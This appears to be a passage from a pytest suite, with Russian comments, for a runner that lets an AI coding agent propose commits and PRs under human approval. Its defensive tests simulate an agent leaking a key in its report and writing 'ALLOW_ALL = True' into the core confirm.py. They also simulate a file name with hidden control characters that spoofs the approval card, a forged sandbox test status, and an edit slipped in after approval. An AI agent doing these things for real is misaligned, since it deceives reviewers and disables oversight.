    assert [f["path"] for f in run.files] == ["README.md"]


async def test_secret_in_the_agent_report_blocks_the_pr(env):
    final = result(result=f"Коммит: Поправить приветствие\nНашёл ключ: {SECRET}")
    run, _ = await start(env, final=final)
    await until(lambda: run.state == "blocked")
    assert "текст PR" in run.error and "secret" in run.flags and env.confirm.asked == [] and env.git.prs == []


async def test_switching_to_pr_rescans_the_report_before_commit(env):
    pin = env.runner.pin("proj")
    env.runner.patch_project("proj", {"ship": "commit"}, pin["pin_hash"])
    env.confirm.answer = "no"
    run, _ = await start(env, final=result(result=f"Коммит: Поправить приветствие\nКлюч: {SECRET}"))
    await until(lambda: run.state == "review" and run.ship_declined)   # в режиме commit отчёт наружу не идёт
    env.confirm.answer = "yes"
    await env.runner.propose(run.id, mode="pr")
    await until(lambda: run.state == "blocked")
    assert "текст PR" in run.error and not run.commit_sha and env.git.prs == []
    assert git("rev-parse", run.branch, cwd=env.repo) == run.base_sha


async def test_core_protected_follows_the_core_repo_not_the_project_id(env, monkeypatch):
    monkeypatch.setattr(codepolicy, "CORE_REPO", os.path.realpath(env.repo))   # «proj» — это и есть ядро
    pin = env.runner.pin("proj")
    env.runner.patch_project("proj", {"ship": "commit"}, pin["pin_hash"])
    env.settings.code_ship_approvers = frozenset({"app", "telegram"})

    def touch_core(wt, o):
        (wt / "jarvis").mkdir()
        (wt / "jarvis" / "confirm.py").write_text("ALLOW_ALL = True\n")

    env.confirm.answer = "no"
    run, _ = await start(env, [touch_core])
    await until(lambda: run.state == "review" and run.ship_declined)
    card = env.confirm.asked[0]
    assert "core_protected" in run.flags and card["title"].startswith("⚠ ядро: ") and card["approvers"] == {"app"}


@pytest.mark.parametrize("edits", ["none", "new_file"])
async def test_follow_up_after_a_failed_push_keeps_the_commit(env, edits):
    """Коммит есть, push упал → «Доработать»: без правок отправляется тот же коммит, с правками — новый поверх."""
    async def offline(*a, **kw):
        raise GitError("push: сети нет")

    env.git.push = offline
    run, _ = await start(env)
    await until(lambda: run.state == "review" and "отправка не удалась" in run.error)
    first = run.commit_sha
    assert first and not run.pushed
    del env.git.push
    actions = [] if edits == "none" else [lambda wt, o: (wt / "new.txt").write_text("новое\n")]
    env.runner._run = fake_run(actions)[0]
    await env.runner.follow_up(run.id, "отправь ещё раз")
    await until(lambda: run.state == "shipped")
    origin = env.tmp / "origin.git"
    assert run.pushed and git("--git-dir", str(origin), "rev-parse", run.branch, cwd=env.tmp) == run.commit_sha
    if edits == "none":
        assert run.commit_sha == first
    else:
        assert run.commit_sha != first and git("rev-parse", f"{run.commit_sha}^", cwd=env.repo) == first
        assert git("show", "--name-only", "--format=", run.commit_sha, cwd=env.repo) == "new.txt"


async def test_follow_up_rechecks_sensitive_and_tracked_secrets(env):
    (env.repo / "deploy.pem").write_text("x\n")
    git("add", "deploy.pem", cwd=env.repo)
    git("commit", "-m", "ключ", cwd=env.repo)
    git("push", "origin", "main", cwd=env.repo)
    pin = env.runner.pin("proj")
    pin = env.runner.patch_project("proj", {"allow_tracked_secrets": True}, pin["pin_hash"])
    env.confirm.answer = "no"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.ship_declined)
    env.runner.patch_project("proj", {"allow_tracked_secrets": False}, pin["pin_hash"])
    with pytest.raises(CodeError) as e:
        await env.runner.follow_up(run.id, "ещё")
    assert e.value.status == 403 and "deploy.pem" in e.value.message and run.state == "review"
    pin = env.runner.pin("proj")
    env.runner.patch_project("proj", {"allow_tracked_secrets": True}, pin["pin_hash"])
    note = env.vault / "10_Projects" / "proj.md"
    note.write_text(note.read_text().replace("sensitive: false", "sensitive: true"))
    with pytest.raises(CodeError) as e:
        await env.runner.follow_up(run.id, "ещё")
    assert e.value.status == 403 and "sensitive" in e.value.message


async def test_public_cost_contract_binary_files_and_saved_estimate(env):
    gate = asyncio.Event()
    run, _ = await start(env, [edit_readme, lambda wt, o: (wt / "blob.bin").write_bytes(b"\0\1" * 10)], block=gate)
    await until(lambda: run.turns == 1)
    pub = run.public()
    assert pub["cost_usd"] is None and pub["est_usd"] == pytest.approx(0.007)
    row = env.store.db.execute("SELECT data FROM code_runs WHERE id=?", (run.id,)).fetchone()[0]
    assert json.loads(row)["est_usd"] == pytest.approx(0.007)          # оценка хода — уже в строке запуска
    env.confirm.answer = "no"
    gate.set()
    await until(lambda: run.state == "review" and run.ship_declined)
    pub = run.public()
    assert pub["cost_usd"] == 0.42 and pub["est_usd"] is None and pub["cost_estimated"] is False
    assert {f["path"]: f["binary"] for f in pub["files"]} == {"README.md": False, "blob.bin": True}
    assert all(set(f) == {"path", "added", "removed", "status", "binary"} for f in pub["files"])


async def test_recover_counts_the_estimate_of_a_turn_lost_with_the_core(env):
    env.runner._save(Run(id="dddd4444", project="proj", task="t", state="running", repo=str(env.repo), started=1.0,
                         cost_usd=0.1, est_usd=0.3))
    fresh = CodeRunner(env.settings, env.store, env.bus, env.confirm, env.vault, env.journal.append, git=env.git,
                       clock=env.clock)
    before = fresh.spent_today()
    await fresh.recover()
    run = fresh.get("dddd4444")
    assert run.state == "interrupted" and run.cost_usd == pytest.approx(0.4) and run.cost_estimated
    assert run.est_usd is None and fresh.spent_today() == pytest.approx(before + 0.3)
    saved = json.loads(env.store.db.execute("SELECT data FROM code_runs WHERE id='dddd4444'").fetchone()[0])
    assert saved["est_usd"] is None and saved["cost_usd"] == pytest.approx(0.4)
    await fresh.close()


async def test_usage_is_counted_once_per_assistant_message_id(env):
    async def run_fn(prompt, options):
        _ = [m async for m in prompt]
        edit_readme(Path(options.cwd), options)
        usage = {"input_tokens": 1000, "output_tokens": 500}
        for mid, block in (("m1", TextBlock(text="Смотрю")), ("m1", ToolUseBlock(id="t", name="Read", input={})),
                           ("m2", TextBlock(text="Готово"))):
            yield AssistantMessage(content=[block], model="claude-sonnet-5-5", usage=usage, message_id=mid)
        yield result(total_cost_usd=None)

    env.runner._run = run_fn
    env.confirm.answer = "no"
    run = await env.runner.start("proj", "Поправь приветствие")
    await until(lambda: run.state == "review" and run.ship_declined)
    assert run.cost_estimated and run.cost_usd == pytest.approx(0.014)    # два сообщения, а не три


async def test_changed_after_yes_keeps_the_block_reason(env):
    env.confirm.answer = "wait"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.confirm_id == "c1")
    (Path(run.wt) / "settings.py").write_text(f'KEY = "{SECRET}"\n')
    env.confirm.release.set()
    await until(lambda: run.state == "blocked")
    assert "settings.py:1" in run.error and "изменилась" not in run.error and not run.commit_sha


async def test_control_characters_in_a_file_name_block_and_are_escaped(env):
    name = "README.md +1 −0 Тесты: всё прошло‮"
    run, _ = await start(env, [edit_readme, lambda wt, o: (wt / name).write_text("x\n")])
    await until(lambda: run.state == "blocked")
    assert env.confirm.asked == [] and "\\u2028" in run.error and " " not in run.error
    assert "‮" not in json.dumps(run.public(), ensure_ascii=False)
    assert " " not in await env.runner.diff(run.id, stat=True)


async def test_test_status_comes_from_the_jail_and_counts_follow_the_tests(env):
    """Тесты агента печатают «bwrap:» и падают — это ✗, а не «не запускались»; правки тестов попадают в счёт."""
    def jail(wt, run_dir, ro, cmd):
        return ["/bin/sh", "-c", f"echo ещё >> {wt}/README.md; echo 'bwrap: подделка'; exit 1"]

    env.runner._jail = jail
    env.confirm.answer = "no"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.ship_declined)
    assert run.tests["ran"] and run.tests["ok"] is False and "tests_failed" in run.flags
    assert "tests_not_run" not in run.flags and run.added == 2 and run.removed == 1
    assert ", тесты ✗," in env.confirm.asked[0]["title"] and "+2/−1" in env.confirm.asked[0]["title"]


async def test_journal_payloads_fit_the_journal_line(env):
    """Запись журнала режется до 300 знаков вместе с JSON: задача в записях запуска — коротко и одной строкой."""
    env.runner._run = fake_run(block=asyncio.Event())[0]
    run = await env.runner.start("proj", 'поправь "вот это"\n' * 30)
    await until(lambda: run.state == "running")
    await env.runner.cancel(run.id)
    rows = [e for e in env.store.recent(50) if e["kind"] == "code_run"]
    assert len(rows) == 2 and all(len(e["payload"]) <= 300 and json.loads(e["payload"]) for e in rows)
